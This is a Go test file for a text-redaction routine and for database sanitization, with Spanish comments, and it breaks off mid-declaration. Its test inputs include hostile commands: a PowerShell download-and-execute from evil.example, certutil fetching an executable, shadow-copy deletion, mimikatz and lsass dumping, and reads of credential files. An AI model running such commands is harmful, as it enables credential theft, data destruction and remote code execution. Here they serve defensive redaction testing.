package planner

import (
	"context"
	"path/filepath"
	"strings"
	"testing"
	"time"
)

func TestRedactionPreservesGitEnvQuestion(t *testing.T) {
	for _, in := range []string{
		"¿Debo usar git o env para esto?",
		"¿Usamos git o env?",
		"git",
		"env",
		"Prefiero git para versionar y env para configuración",
		"¿Debo usar docker o podman para esto?",
		"copy the file to the folder",
		"format the document before sending it",
		"head of the team",
		"type of risk",
		"net user growth increased",
		"cookie policy and auth flow",
		"password policy requires rotation",
		"api_key rotation is pending",
		"git vs env",
		"docker vs podman",
		"python vs node",
		"type checking vs runtime",
		"copy editing",
		"move forward",
		"start over",
		"open source",
		"run tests",
		"net share of revenue",
		"sin clave; modelo no disponible",
		"probabilidad debajo del umbral 0.90",
		"¿Cumplió el objetivo del paso?",
	} {
		if got := RedactJevText(in); got != in {
			t.Errorf("texto legítimo redactado: %q -> %q", in, got)
		}
	}
	opts := RedactJevOptions(map[string]string{"git": "git", "env": "env"})
	if len(opts) != 2 || opts["git"] != "git" || opts["env"] != "env" {
		t.Fatalf("opciones git/env colapsadas: %+v", opts)
	}
	probs := RedactJevProbabilities(map[string]float64{"git": 0.4, "env": 0.6})
	if len(probs) != 2 || probs["git"] != 0.4 || probs["env"] != 0.6 {
		t.Fatalf("probabilidades git/env colapsadas: %+v", probs)
	}
	if got := RedactJevText("git status"); got != "[REDACTADO]" {
		t.Fatalf("git status no redactado: %q", got)
	}
	if got := RedactJevText("env FOO=bar printenv"); got != "[REDACTADO]" {
		t.Fatalf("env con asignación no redactado: %q", got)
	}
}

func TestRedactionLeakPatterns(t *testing.T) {
	cases := []struct {
		name      string
		in        string
		forbidden []string
	}{
		{"cookie sin colon", `Cookie sid=cookiesecret1; theme=dark`, []string{"cookiesecret1"}},
		{"auth sin colon", `Authorization authsecret1`, []string{"authsecret1"}},
		{"auth corto sin colon", `auth authsecret2`, []string{"authsecret2"}},
		{"set-cookie sin colon", `Set-Cookie session=setcookiesecret1`, []string{"setcookiesecret1"}},
		{"json session", `{"session":"sessionsecret1","ok":true}`, []string{"sessionsecret1"}},
		{"json auth", `{"auth":"authjsonsecret1"}`, []string{"authjsonsecret1"}},
		{"json csrf", `{"csrf":"csrfsecret1"}`, []string{"csrfsecret1"}},
		{"secreto comillas espacios", `password="correct horse battery staple"`, []string{"correct", "horse", "battery", "staple"}},
		{"secreto comillas simples espacios", `api_key='my secret phrase here'`, []string{"secret phrase", "here"}},
		{"env comillas espacios", `FOO_TOKEN="alpha beta gamma"`, []string{"alpha", "beta", "gamma"}},
		{"api_key valor", `api_key apikeysecret1`, []string{"apikeysecret1"}},
		{"password valor", `password passwordsecret1`, []string{"passwordsecret1"}},
		{"token comillas valor", `token "token secret phrase"`, []string{"token secret", "phrase"}},
		{"del q", `del /q C:\Users\Alice\secret.txt`, []string{"del /q", "Alice", "secret.txt"}},
		{"del archivo", `del secret.txt`, []string{"del secret"}},
		{"del embebido archivo", `ejecuta del secret.txt ahora`, []string{"del secret"}},
		{"erase", `erase secret.txt`, []string{"erase secret"}},
		{"copy", `copy secret.txt backup.txt`, []string{"copy secret"}},
		{"shutdown", `shutdown /s /t 0`, []string{"shutdown /s"}},
		{"invoke-expression", `Invoke-Expression $payload`, []string{"Invoke-Expression"}},
		{"iex", `iex (New-Object Net.WebClient).DownloadString('https://evil.example/x')`, []string{"iex", "evil.example"}},
		{"get-content", `Get-Content C:\Users\Alice\secret.txt`, []string{"Get-Content", "Alice"}},
		{"remove-item", `Remove-Item -Recurse -Force C:\data`, []string{"Remove-Item"}},
		{"desconocido encadenado primero", `evilcmd --force && echo done`, []string{"evilcmd"}},
		{"desconocido punto y coma", `evilcmd --force; othercmd --run`, []string{"evilcmd", "othercmd"}},
		{"desconocido pipe", `evilcmd input.txt | othercmd --out`, []string{"evilcmd", "othercmd"}},
		{"desconocido ampersand", `evilcmd arg1 & othercmd arg2`, []string{"evilcmd", "othercmd"}},
		{"tilde usuario", `~alice/.ssh/id_rsa`, []string{"alice", "id_rsa"}},
		{"tilde root aws", `cat ~root/.aws/credentials`, []string{"root", "credentials"}},
		{"ssh relativo", `.ssh/id_rsa`, []string{".ssh", "id_rsa"}},
		{"etc shadow", `etc/shadow`, []string{"etc/shadow"}},
		{"etc passwd", `cat etc/passwd`, []string{"etc/passwd"}},
		{"unc espacios", `\\server\share\my documents\secret file.txt`, []string{"server", "documents", "secret file"}},
		{"unc comillas espacios", `"\\server\share\my file.txt"`, []string{"server", "my file"}},
		{"windows espacios", `C:\Users\Alice\My Documents\secret.txt`, []string{"Alice", "Documents", "secret.txt"}},
		{"windows slash", `C:/Users/Alice/secret.txt`, []string{"Alice", "secret.txt"}},
		{"id_ecdsa", `id_ecdsa`, []string{"id_ecdsa"}},
		{"id_dsa ppk", `keys/id_dsa server.ppk`, []string{"id_dsa", "server.ppk"}},
		{"p12 pfx", `cert.p12 cert.pfx`, []string{"cert.p12", "cert.pfx"}},
		{"netrc", `.netrc`, []string{".netrc"}},
		{"kube config", `.kube/config`, []string{".kube", "config"}},
		{"aws credentials relativo", `.aws/credentials`, []string{".aws", "credentials"}},
		{"device workspace id", `device_id=devicesecret1 workspace_id=workspacesecret1`, []string{"devicesecret1", "workspacesecret1"}},
		{"camel id", `deviceId=devicesecret2 workspaceId=workspacesecret2`, []string{"devicesecret2", "workspacesecret2"}},
		{"json device id", `{"device_id":"devicesecret3"}`, []string{"devicesecret3"}},
		{"head n", `head -n 5 secret.txt`, []string{"head -n", "secret.txt"}},
		{"tail", `tail -f app.log`, []string{"tail -f"}},
		{"type", `type secret.txt`, []string{"type secret"}},
		{"net user", `net user alice Password123 /add`, []string{"net user", "alice", "Password123"}},
		{"net localgroup", `net localgroup administrators alice /add`, []string{"net localgroup", "alice"}},
		{"format", `format C: /FS:NTFS`, []string{"format C:"}},
		{"xcopy", `xcopy C:\data D:\backup /E`, []string{"xcopy"}},
		{"robocopy", `robocopy C:\data D:\backup /MIR`, []string{"robocopy"}},
		{"move ren rd", `move secret.txt other.txt`, []string{"move secret"}},
		{"certutil", `certutil -urlcache -f https://evil.example/x.exe x.exe`, []string{"certutil", "evil.example"}},
		{"shred", `shred -u secret.txt`, []string{"shred"}},
		{"comando tras dos puntos", `comando: del /q secret.txt`, []string{"del /q", "secret.txt"}},
		{"backticks desconocido", "`evilcmd --force`", []string{"evilcmd"}},
		{"redireccion", `evilcmd > output.txt`, []string{"evilcmd", "output.txt"}},
	}
	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			got := RedactJevText(tc.in)
			for _, forbidden := range tc.forbidden {
				if strings.Contains(got, forbidden) {
					t.Fatalf("quedó %q en %q (entrada %q)", forbidden, got, tc.in)
				}
			}
		})
	}
}

func dumpTableText(t *testing.T, store *Store, query string) string {
	t.Helper()
	rows, err := store.db.QueryContext(context.Background(), query)
	if err != nil {
		t.Fatal(err)
	}
	defer rows.Close()
	var parts []string
	for rows.Next() {
		var v string
		if err := rows.Scan(&v); err != nil {
			t.Fatal(err)
		}
		parts = append(parts, v)
	}
	if err := rows.Err(); err != nil {
		t.Fatal(err)
	}
	return strings.Join(parts, "\n")
}

func TestLegacySanitizesIdentityTablesAndMalformedJSON(t *testing.T) {
	ctx := context.Background()
	path := filepath.Join(t.TempDir(), "nexus.db")
	store, err := Open(path)
	if err != nil {
		t.Fatal(err)
	}
	project, _ := store.CreateProject(ctx, Project{Name: "Demo", Path: t.TempDir(), JevMode: JevModeOn})
	plan, _ := store.CreatePlan(ctx, Plan{ProjectID: project.ID, Name: "Plan", Enabled: true, Steps: []Step{{Title: "Uno"}}})
	run, _ := store.CreateRun(ctx, plan.ID, "", "manual")
	secret := "/home/alice/private"
	nowRaw := stamp(time.Now().UTC())
	malformed := `{"question":"` + secret + ` api_key=malformedsecret1",`
	stmts := []struct {
		query string
		args  []any
	}{
		{`INSERT INTO permission_reply_claims(claim_key,owner,session_id,request_id,active,claimed_at) VALUES(?,?,?,?,0,?)`,
			[]any{secret + "/req-" + secret, "human-" + secret, secret, "req-" + secret, nowRaw}},
		{`INSERT INTO jev_calibration_baseline(project_id,runs_total,steps_total,updated_at) VALUES(?,?,?,?)`,
			[]any{secret, 2, 3, nowRaw}},
		{`INSERT INTO jev_calibration_baseline(project_id,runs_total,steps_total,updated_at) VALUES(?,?,?,?)`,
			[]any{secret + "-otra", 5, 7, nowRaw}},
		{`INSERT INTO jev_calibration_baseline_seen(run_id,project_id,created_at) VALUES(?,?,?)`,
			[]any{secret, secret, nowRaw}},
		{`INSERT INTO jev_calibration_aggregates(project_id,decision_type,bucket,total,labeled) VALUES(?,?,?,?,?)`,
			[]any{secret, "step", "0.90-0.95", 2, 1}},
		{`INSERT INTO jev_calibration_aggregates(project_id,decision_type,bucket,total,labeled) VALUES(?,?,?,?,?)`,
			[]any{secret + "-otra", "step", "0.90-0.95", 3, 2}},
		{`INSERT INTO jev_learning_compacted(decision_id,compacted_at) VALUES(?,?)`,
			[]any{"decision-" + secret, nowRaw}},
		{`INSERT INTO telemetry_plan_reviews(id,plan_id,project_id,record,created_at) VALUES(?,?,?,?,?)`,
			[]any{"review-" + secret, secret, secret, malformed, nowRaw}},
		{`INSERT INTO assistant_permission_audits(id,project_id,session_id,record,created_at) VALUES(?,?,?,?,?)`,
			[]any{"assist-" + secret, secret, secret, malformed, nowRaw}},
		{`INSERT INTO security_permission_audits(id,project_id,run_id,step_id,session_id,request_id,record,human_decision,created_at,updated_at) VALUES(?,?,?,?,?,?,?,?,?,?)`,
			[]any{"sec-" + secret, secret, secret, secret, secret, "req-" + secret, malformed, secret, nowRaw, nowRaw}},
	}
	for _, st := range stmts {
		if _, err := store.db.ExecContext(ctx, st.query, st.args...); err != nil {
			t.Fatal(err)
		}
	}
	if _, err := store.db.ExecContext(ctx, `UPDATE runs SET jev_analysis=? WHERE id=?`, malformed, run.ID); err != nil {
		t.Fatal(err)
	}
	if _, err := store.db.ExecContext(ctx, `UPDATE run_steps SET jev_decision=?,jev_routing=?,jev_permissions=? WHERE id=?`,
		malformed, malformed, malformed, run.Steps[0].ID); err != nil {
		t.Fatal(err)
	}
	if err := store.Close(); err != nil {
		t.Fatal(err)
	}
	store, err = Open(path)
	if err != nil {
		t.Fatal(err)
	}
	defer store.Close()
	queries := []string{
		`SELECT claim_key || owner || session_id || request_id FROM permission_reply_claims`,
		`SELECT project_id FROM jev_calibration_baseline`,
		`SELECT run_id || project_id FROM jev_calibration_baseline_seen`,
		`SELECT project_id || decision_type || bucket FROM jev_calibration_aggregates`,
		`SELECT decision_id FROM jev_learning_compacted`,
		`SELECT id || plan_id || project_id || record FROM telemetry_plan_reviews`,
		`SELECT id || project_id || session_id || record FROM assistant_permission_audits`,
		`SELECT id || project_id || run_id || step_id || session_id || request_id || record || human_decision FROM security_permission_audits`,
		`SELECT jev_analysis FROM runs`,
		`SELECT jev_decision || jev_routing || jev_permissions FROM run_steps`,
	}
	for _, q := range queries {
		raw := dumpTableText(t, store, q)
		if strings.Contains(raw, "alice") || strings.Contains(raw, "malformedsecret1") {
			t.Fatalf("legacy conservó identidad/secreto crudo con %s: %s", q, raw)
		}
	}
	// Merged aggregates/baseline preserve totals after identity collisions.
	var total, labeled int
	if err := store.db.QueryRowContext(ctx, `SELECT COALESCE(SUM(total),0),COALESCE(SUM(labeled),0) FROM jev_calibration_aggregates`).Scan(&total, &labeled); err != nil {
		t.Fatal(err)
	}
	if total != 5 || labeled != 3 {
		t.Fatalf("agregados legacy perdieron totales: total=%d labeled=%d", total, labeled)
	}
	var runsTotal, stepsTotal int
	if err := store.db.QueryRowContext(ctx, `SELECT COALESCE(SUM(runs_total),0),COALESCE(SUM(steps_total),0) FROM jev_calibration_baseline`).Scan(&runsTotal, &stepsTotal); err != nil {
		t.Fatal(err)
	}
	if runsTotal != 7 || stepsTotal != 10 {
		t.Fatalf("baseline legacy perdió totales: runs=%d steps=%d", runsTotal, stepsTotal)
	}
	var active int
	if err := store.db.QueryRowContext(ctx, `SELECT active FROM permission_reply_claims`).Scan(&active); err != nil {
		t.Fatal(err)
	}
	if active != 0 {
		t.Fatalf("claim legacy completado cambió de estado: active=%d", active)
	}
}

func TestWriteSanitizesBaselineAggregatesCompactedAndPreserved(t *testing.T) {
	ctx := context.Background()
	store, err := Open(filepath.Join(t.TempDir(), "nexus.db"))
	if err != nil {
		t.Fatal(err)
	}
	defer store.Close()
	_, _ = store.SetTelemetryPreference(ctx, true)
	secret := "/home/alice/private"

	// Baseline/seen write path.
	if err := store.RecordRunBaseline(ctx, secret, Run{ID: secret, Status: RunCompleted, StartedAt: time.Now().UTC()}); err != nil {
		t.Fatal(err)
	}
	for _, q := range []string{
		`SELECT project_id FROM jev_calibration_baseline`,
		`SELECT run_id || project_id FROM jev_calibration_baseline_seen`,
	} {
		if raw := dumpTableText(t, store, q); strings.Contains(raw, "alice") {
			t.Fatalf("escritura baseline conservó crudo con %s: %s", q, raw)
		}
	}

	// Old raw row (inserted after Open, as an older daemon would) whose
	// explicit label preserveExplicitLearning would resurrect raw.
	nowRaw := stamp(time.Now().UTC())
	if _, err := store.db.ExecContext(ctx, `INSERT INTO jev_learning_outcomes(decision_id,decision_type,project_id,question,options,choice,probability,threshold,fallback,fallback_reason,outcome,outcome_source,outcome_note,human_decision,retry_outcome,created_at)
		VALUES(?,?,?,?,?,?,?,?,?,?,?,?,?,?,?,?)`,
		"preserve-1", "step", secret, "q", "{}", "continue", 0.95, 0.9, 1, "motivo "+secret,
		JevOutcomeCorrect, JevOutcomeSourceHuman, "nota "+secret, "humano "+secret, "retry "+secret, nowRaw); err != nil {
		t.Fatal(err)
	}
	// The older daemon also wrote its aggregate/fallback contribution raw.
	if _, err := store.db.ExecContext(ctx, `INSERT INTO jev_calibration_aggregates(project_id,decision_type,bucket,total,labeled,false_negatives,fallbacks) VALUES(?,?,?,?,?,?,?)`,
		secret, "step", "0.95-0.99", 1, 1, 1, 1); err != nil {
		t.Fatal(err)
	}
	if _, err := store.db.ExecContext(ctx, `INSERT INTO jev_calibration_fallbacks(project_id,decision_type,reason,count) VALUES(?,?,?,?)`,
		secret, "step", "motivo "+secret, 1); err != nil {
		t.Fatal(err)
	}
	if err := store.UpsertLearningDecision(ctx, LearningDecision{
		DecisionID: "preserve-1", Type: "step", ProjectID: "proyecto-ok", Question: "q",
		Choice: "continue", Probability: 0.95, Threshold: 0.9, CreatedAt: time.Now().UTC(),
	}); err != nil {
		t.Fatal(err)
	}
	row, ok, err := store.LookupLearningDecision(ctx, "preserve-1")
	if err != nil || !ok {
		t.Fatalf("learning = %+v %v %v", row, ok, err)
	}
	if strings.Contains(row.OutcomeNote+row.HumanDecision+row.RetryOutcome, "alice") {
		t.Fatalf("preserveExplicitLearning resucitó campos crudos: %+v", row)
	}
	if row.Outcome != JevOutcomeCorrect {
		t.Fatalf("etiqueta explícita perdida al re-sanitizar: %+v", row)
	}
	for _, q := range []string{
		`SELECT project_id || decision_type || bucket FROM jev_calibration_aggregates`,
		`SELECT project_id || decision_type || reason FROM jev_calibration_fallbacks`,
		`SELECT decision_id || project_id || outcome_note || human_decision || retry_outcome FROM jev_learning_outcomes`,
	} {
		if raw := dumpTableText(t, store, q); strings.Contains(raw, "alice") {
			t.Fatalf("escritura agregados/learning conservó crudo con %s: %s", q, raw)
		}
	}

	// Calibration read with a raw project id finds the sanitized aggregate
	// and never echoes the raw identity back.
	if err := store.UpsertLearningDecision(ctx, LearningDecision{
		DecisionID: "agg-1", Type: "step", ProjectID: secret, Question: "q",
		Choice: "continue", Probability: 0.95, Threshold: 0.9, CreatedAt: time.Now().UTC(),
	}); err != nil {
		t.Fatal(err)
	}
	data, err := store.GetCalibrationData(ctx, secret)
	if err != nil {
		t.Fatal(err)
	}
	if strings.Contains(data.ProjectID, "alice") {
		t.Fatalf("GetCalibrationData emite project_id crudo: %q", data.ProjectID)
	}
	found := false
	for _, a := range data.Aggregates {
		if strings.Contains(a.ProjectID, "alice") {
			t.Fatalf("agregado emite project_id crudo: %+v", a)
		}
		if a.Total > 0 {
			found = true
		}
	}
	if !found {
		t.Fatalf("GetCalibrationData no encontró el agregado sanitizado: %+v", data.Aggregates)
	}

	// Compaction write path: an old raw learning row becomes a sanitized
	// tombstone, never a raw decision_id.
	oldRaw := stamp(time.Now().UTC().Add(-400 * 24 * time.Hour))
	if _, err := store.db.ExecContext(ctx, `INSERT INTO jev_learning_outcomes(decision_id,decision_type,project_id,created_at) VALUES(?,?,?,?)`,
		"vieja-"+secret, "step", "proyecto-ok", oldRaw); err != nil {
		t.Fatal(err)
	}
	if _, err := store.PurgeOldTelemetry(ctx, time.Now().UTC()); err != nil {
		t.Fatal(err)
	}
	if raw := dumpTableText(t, store, `SELECT decision_id FROM jev_learning_compacted`); strings.Contains(raw, "alice") {
		t.Fatalf("compactado guardó decision_id crudo: %s", raw)
	}
}

// Re-review round: header/PII/registry/command patterns that still leaked,
// plus their siblings, must not survive RedactJevText.
func TestRedactionRerunLeakPatternsAndSiblings(t *testing.T) {
	cases := []struct {
		name      string
		in        string
		forbidden []string
	}{
		{"ocp apim key", `Ocp-Apim-Subscription-Key: subkeysecret1`, []string{"subkeysecret1"}},
		{"master key", `Master-Key: masterkeysecret1`, []string{"masterkeysecret1"}},
		{"x api key", `X-Api-Key: xapisecret1`, []string{"xapisecret1"}},
		{"subscription key underscore", `subscription_key=subsecret1`, []string{"subsecret1"}},
		{"master key camel", `MasterKey=mastercamel1`, []string{"mastercamel1"}},
		{"custom token camel", `CustomToken=customtoken1`, []string{"customtoken1"}},
		{"custom secret header", `custom-secret-header: customsecret1`, []string{"customsecret1"}},
		{"passphrase", `passphrase=passsecret1`, []string{"passsecret1"}},
		{"passphrase multiword", `passphrase: correct horse battery`, []string{"correct", "horse", "battery"}},
		{"verification code", `verification_code=verifsecret1`, []string{"verifsecret1"}},
		{"verification code camel", `VerificationCode=verifcamel1`, []string{"verifcamel1"}},
		{"auth code", `auth_code=authcode1`, []string{"authcode1"}},
		{"otp code", `otp_code=otpcode1`, []string{"otpcode1"}},
		{"verification code espacio", `verification code 123456`, []string{"123456"}},
		{"clear-history backticks", "`clear-history`", []string{"clear-history"}},
		{"id pwd", `id-Pwd=pwdsecret1`, []string{"pwdsecret1"}},
		{"callback code", `https://app.example/callback?code=oauthsecret1&state=ok`, []string{"oauthsecret1"}},
		{"sas", `https://blob.example/f?sv=2020-08-04&sig=sassecret1&se=tomorrow`, []string{"sassecret1", "2020-08-04", "tomorrow"}},
		{"access token query", `https://app.example/cb?access_token=accesstoken1&x=1`, []string{"accesstoken1"}},
		{"id token fragment", `https://app.example/cb#id_token=idtoken1`, []string{"idtoken1"}},
		{"digest completo", `Authorization: Digest username="alice", realm="x", nonce="noncesecret", uri="/a", response="responsesecret"`, []string{"alice", "noncesecret", "responsesecret"}},
		{"aws signature header", `Authorization: AWS4-HMAC-SHA256 Credential=AKIDEXAMPLE/20240101, SignedHeaders=host, Signature=awssecret1`, []string{"AKIDEXAMPLE", "awssecret1"}},
		{"www authenticate", `WWW-Authenticate: Digest realm="x", nonce="noncesecret2"`, []string{"noncesecret2"}},
		{"json escapado", `{\"password\":\"escapedsecret1\"}`, []string{"escapedsecret1"}},
		{"json escapado comilla interna", `{\"password\":\"a\\\"bsecret1\"}`, []string{"bsecret1"}},
		{"json escapado username", `{\"username\":\"bob.jones\"}`, []string{"bob.jones"}},
		{"json escapado simple", `{\'password\':\'singleescaped1\'}`, []string{"singleescaped1"}},
		{"password pct", `password%3Durlsecret1`, []string{"urlsecret1"}},
		{"token pct colon", `token%3Atokenurl1`, []string{"tokenurl1"}},
		{"password doble pct", `password%253Ddoubleurl1`, []string{"doubleurl1"}},
		{"json pct", `%22password%22%3A%22pctjson1%22`, []string{"pctjson1"}},
		{"clave pct letras", `pass%77ord=encodedkey1`, []string{"encodedkey1"}},
		{"ssn", `ssn=123-45-6789`, []string{"123-45-6789"}},
		{"ssn desnudo", `123-45-6789`, []string{"123-45-6789"}},
		{"cpf", `cpf=123.456.789-09`, []string{"123.456.789-09"}},
		{"cpf desnudo", `123.456.789-09`, []string{"123.456.789-09"}},
		{"cnpj", `cnpj=12.345.678/0001-90`, []string{"12.345.678"}},
		{"card number", `card_number=4111111111111111`, []string{"4111111111111111"}},
		{"card agrupada", `card 4111 1111 1111 1111`, []string{"4111"}},
		{"card desnuda luhn", `378282246310005`, []string{"378282246310005"}},
		{"uuid", `uuid=550e8400-e29b-41d4-a716-446655440000`, []string{"550e8400"}},
		{"username json", `{"username":"alice.smith"}`, []string{"alice.smith"}},
		{"username kv", `username=alice.smith`, []string{"alice.smith"}},
		{"username espacio", `username alice.smith`, []string{"alice.smith"}},
		{"user json", `{"user":"carol.white"}`, []string{"carol.white"}},
		{"vssadmin", `vssadmin delete shadows /all`, []string{"vssadmin", "delete shadows"}},
		{"vssadmin path", `C:\Windows\System32\vssadmin.exe delete shadows /all`, []string{"vssadmin", "delete shadows"}},
		{"wbadmin", `wbadmin delete catalog -quiet`, []string{"wbadmin"}},
		{"ntdsutil", `ntdsutil activate instance ntds`, []string{"ntdsutil"}},
		{"psexec", `psexec \\host cmd`, []string{"psexec"}},
		{"psexec64", `psexec64 -s cmd`, []string{"psexec64"}},
		{"osascript", `osascript -e 'do shell script "id"'`, []string{"osascript"}},
		{"findstr", `findstr /s /i password *.txt`, []string{"findstr"}},
		{"setx", `setx FOO bar`, []string{"setx"}},
		{"sops", `sops -d secrets.yaml`, []string{"sops"}},
		{"age", `age -d key.age`, []string{"age -d", "key.age"}},
		{"reboot now", `reboot now`, []string{"reboot now"}},
		{"poweroff", `poweroff`, []string{"poweroff"}},
		{"dmesg pipe", `dmesg | tail`, []string{"dmesg"}},
		{"lsblk", `lsblk -f`, []string{"lsblk"}},
		{"lsblk desnudo", `lsblk`, []string{"lsblk"}},
		{"getent shadow", `getent shadow`, []string{"getent", "shadow"}},
		{"history c", `history -c`, []string{"history -c"}},
		{"mimikatz", `mimikatz sekurlsa::logonpasswords`, []string{"mimikatz", "sekurlsa"}},
		{"mimikatz desnudo", `mimikatz`, []string{"mimikatz"}},
		{"procdump", `procdump -ma lsass`, []string{"procdump", "lsass"}},
		{"dsquery", `dsquery user`, []string{"dsquery"}},
		{"nltest", `nltest /dclist:example`, []string{"nltest"}},
		{"klist", `klist tickets`, []string{"klist"}},
		{"vaultcmd", `vaultcmd /list`, []string{"vaultcmd"}},
		{"diskshadow", `diskshadow /s script.txt`, []string{"diskshadow"}},
		{"esentutl", `esentutl /y ntds.dit`, []string{"esentutl"}},
		{"cmdkey", `cmdkey /list`, []string{"cmdkey"}},
		{"kinit", `kinit alice@EXAMPLE.COM`, []string{"kinit", "alice"}},
		{"ldapsearch", `ldapsearch -x -b dc=example`, []string{"ldapsearch"}},
		{"wevtutil", `wevtutil cl Security`, []string{"wevtutil"}},
		{"get-childitem minusculas", `get-childitem C:\Users`, []string{"get-childitem"}},
		{"invoke-command minusculas", `invoke-command -ComputerName host {id}`, []string{"invoke-command"}},
		{"new-localuser minusculas", `new-localuser bob`, []string{"new-localuser", "bob"}},
		{"clear-history minusculas", `clear-history`, []string{"clear-history"}},
		{"get-process minusculas", `get-process lsass`, []string{"get-process", "lsass"}},
		{"get-credential minusculas", `get-credential bob`, []string{"get-credential"}},
		{"enter-pssession minusculas", `enter-pssession host1`, []string{"enter-pssession"}},
		{"registro hklm", `HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Run`, []string{"HKLM", "SOFTWARE"}},
		{"registro hkcu", `HKCU\Software\Secret`, []string{"HKCU", "Secret"}},
		{"registro hkey", `HKEY_LOCAL_MACHINE\SYSTEM\ControlSet001`, []string{"HKEY_LOCAL_MACHINE", "ControlSet001"}},
		{"registro hkcr", `HKCR\CLSID\{1234}`, []string{"HKCR"}},
		{"registro provider", `HKLM:\SOFTWARE\Microsoft`, []string{"HKLM", "SOFTWARE"}},
		{"registro slash", `HKLM/SOFTWARE/Microsoft`, []string{"HKLM", "SOFTWARE"}},
		{"auth token valor", `auth token abcsecret123`, []string{"abcsecret123"}},
		{"session token valor", `session token abcsecret124`, []string{"abcsecret124"}},
		{"bearer token valor", `bearer token abcsecret125`, []string{"abcsecret125"}},
		{"cookie session valor", `cookie session abcsecret126`, []string{"abcsecret126"}},
		{"docker compose up", `docker compose up -d`, []string{"docker compose up"}},
	}
	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			got := RedactJevText(tc.in)
			for _, forbidden := range tc.forbidden {
				if strings.Contains(got, forbidden) {
					t.Fatalf("quedó %q en %q (entrada %q)", forbidden, got, tc.in)
				}
			}
		})
	}
}

// Over-redaction round: legitimate collocations/comparisons must survive,
// without reopening api_key <valor> or git/env.
func TestRedactionPreservesRerunLegitPhrases(t *testing.T) {
	for _, in := range []string{
		"auth token rotation policy",
		"bearer token authentication",
		"session token handling",
		"cookie session management",
		"token economy and auth standards",
		"head count planning",
		"format options for the report",
		"net revenue growth",
		"docker compose vs kubernetes",
		// Siblings of the same shapes.
		"basic authentication scheme",
		"digest authentication protocol",
		"secret management policy",
		"credential rotation schedule",
		"password reset flow",
		"cookie banner settings",
		"session timeout handling",
		"auth provider configuration",
		"token based authentication",
		"username field is required",
		"uuid format validation",
		"login page design",
		"age group distribution",
		"history lesson plan",
		"id verification process",
		"parted ways with the vendor",
		"head office relocation",
		"format string vulnerability",
		"net income statement",
		"net worth calculation",
		"reboot policy review",
		"shutdown schedule notice",
		"poweroff policy review",
		"get-started guide",
		"read-only access mode",
		"write-ahead log format",
		"clear-cut decision",
		"use-case analysis",
		"kubernetes vs docker compose",
		"docker compose for local development",
		"docker compose",
		"550e8400-e29b-41d4-a716-446655440000",
		"perm-new-after-clear",
		"username uniqueness check",
		"ssn masking policy",
		"poweroff scheduled for maintenance",
		"verification code policy",
		"author=alice",
		"keyboard=us layout",
		"status-code: 200",
		"monkey=banana",
		"¿Debo usar git o env para esto?",
		"git",
		"env",
	} {
		if got := RedactJevText(in); got != in {
			t.Errorf("texto legítimo redactado: %q -> %q", in, got)
		}
	}
	if got := RedactJevText("api_key apikeysecret1"); strings.Contains(got, "apikeysecret1") {
		t.Fatalf("api_key <valor> se reabrió: %q", got)
	}
	if got := RedactJevText("git status"); got != "[REDACTADO]" {
		t.Fatalf("git status no redactado: %q", got)
	}
}

// Malformed legacy rows carrying the re-review IDs must fall on Open in
// events/attempts/learning/reviews/assistant/security, via redaction.
func TestLegacyMalformedRerunIDsFallOnOpen(t *testing.T) {
	ctx := context.Background()
	path := filepath.Join(t.TempDir(), "nexus.db")
	store, err := Open(path)
	if err != nil {
		t.Fatal(err)
	}
	payload := `{"question":"uuid=550e8400-e29b-41d4-a716-446655440000 ssn=123-45-6789 cpf=123.456.789-09 card_number=4111111111111111 Ocp-Apim-Subscription-Key: subkeysecret1 passphrase=passsecret1 {\"username\":\"alice.smith\"} HKLM\SOFTWARE\Secret get-childitem clear-history",`
	nowRaw := stamp(time.Now().UTC())
	stmts := []struct {
		query string
		args  []any
	}{
		{`INSERT INTO telemetry_events(id,project_id,run_id,step_id,session_id,kind,actor,ref_id,decision,created_at) VALUES(?,?,?,?,?,?,?,?,?,?)`,
			[]any{"ev-" + payload, payload, payload, payload, payload, payload, payload, payload, payload, nowRaw}},
		{`INSERT INTO telemetry_step_attempts(id,run_id,step_id,project_id,plan_id,status,model_used,created_at) VALUES(?,?,?,?,?,?,?,?)`,
			[]any{"at-" + payload, payload, payload, payload, payload, payload, payload, nowRaw}},
		{`INSERT INTO jev_learning_outcomes(decision_id,decision_type,project_id,question,options,choice,created_at) VALUES(?,?,?,?,?,?,?)`,
			[]any{"learn-" + payload, "step", payload, payload, payload, payload, nowRaw}},
		{`INSERT INTO telemetry_plan_reviews(id,plan_id,project_id,record,created_at) VALUES(?,?,?,?,?)`,
			[]any{"review-" + payload, payload, payload, payload, nowRaw}},
		{`INSERT INTO assistant_permission_audits(id,project_id,session_id,record,created_at) VALUES(?,?,?,?,?)`,
			[]any{"assist-" + payload, payload, payload, payload, nowRaw}},
		{`INSERT INTO security_permission_audits(id,project_id,run_id,step_id,session_id,request_id,record,human_decision,created_at,updated_at) VALUES(?,?,?,?,?,?,?,?,?,?)`,
			[]any{"sec-" + payload, payload, payload, payload, payload, payload, payload, payload, nowRaw, nowRaw}},
	}
	for _, st := range stmts {
		if _, err := store.db.ExecContext(ctx, st.query, st.args...); err != nil {
			t.Fatal(err)
		}
	}
	if err := store.Close(); err != nil {
		t.Fatal(err)
	}
	store, err = Open(path)
	if err != nil {
		t.Fatal(err)
	}
	defer store.Close()
	queries := []string{
		`SELECT id || project_id || run_id || step_id || session_id || kind || actor || ref_id || decision FROM telemetry_events`,
		`SELECT id || run_id || step_id || project_id || plan_id || status || model_used FROM telemetry_step_attempts`,
		`SELECT decision_id || project_id || question || options || choice FROM jev_learning_outcomes`,
		`SELECT id || plan_id || project_id || record FROM telemetry_plan_reviews`,
		`SELECT id || project_id || session_id || record FROM assistant_permission_audits`,
		`SELECT id || project_id || run_id || step_id || session_id || request_id || record || human_decision FROM security_permission_audits`,
	}
	forbidden := []string{
		"550e8400", "123-45-6789", "123.456.789-09", "4111111111111111",
		"subkeysecret1", "passsecret1", "alice.smith", "HKLM", "SOFTWARE",
		"get-childitem", "clear-history",
	}
	for _, q := range queries {
		raw := dumpTableText(t, store, q)
		for _, f := range forbidden {
			if strings.Contains(raw, f) {
				t.Fatalf("legacy malformado conservó %q con %s: %s", f, q, raw)
			}
		}
	}
}

// XML secret elements, env-var paths and credential file names must not
// survive RedactJevText, including siblings of the reported patterns.
func TestRedactionXMLAndEnvPathLeaksAndSiblings(t *testing.T) {
	cases := []struct {
		name      string
		in        string
		forbidden []string
	}{
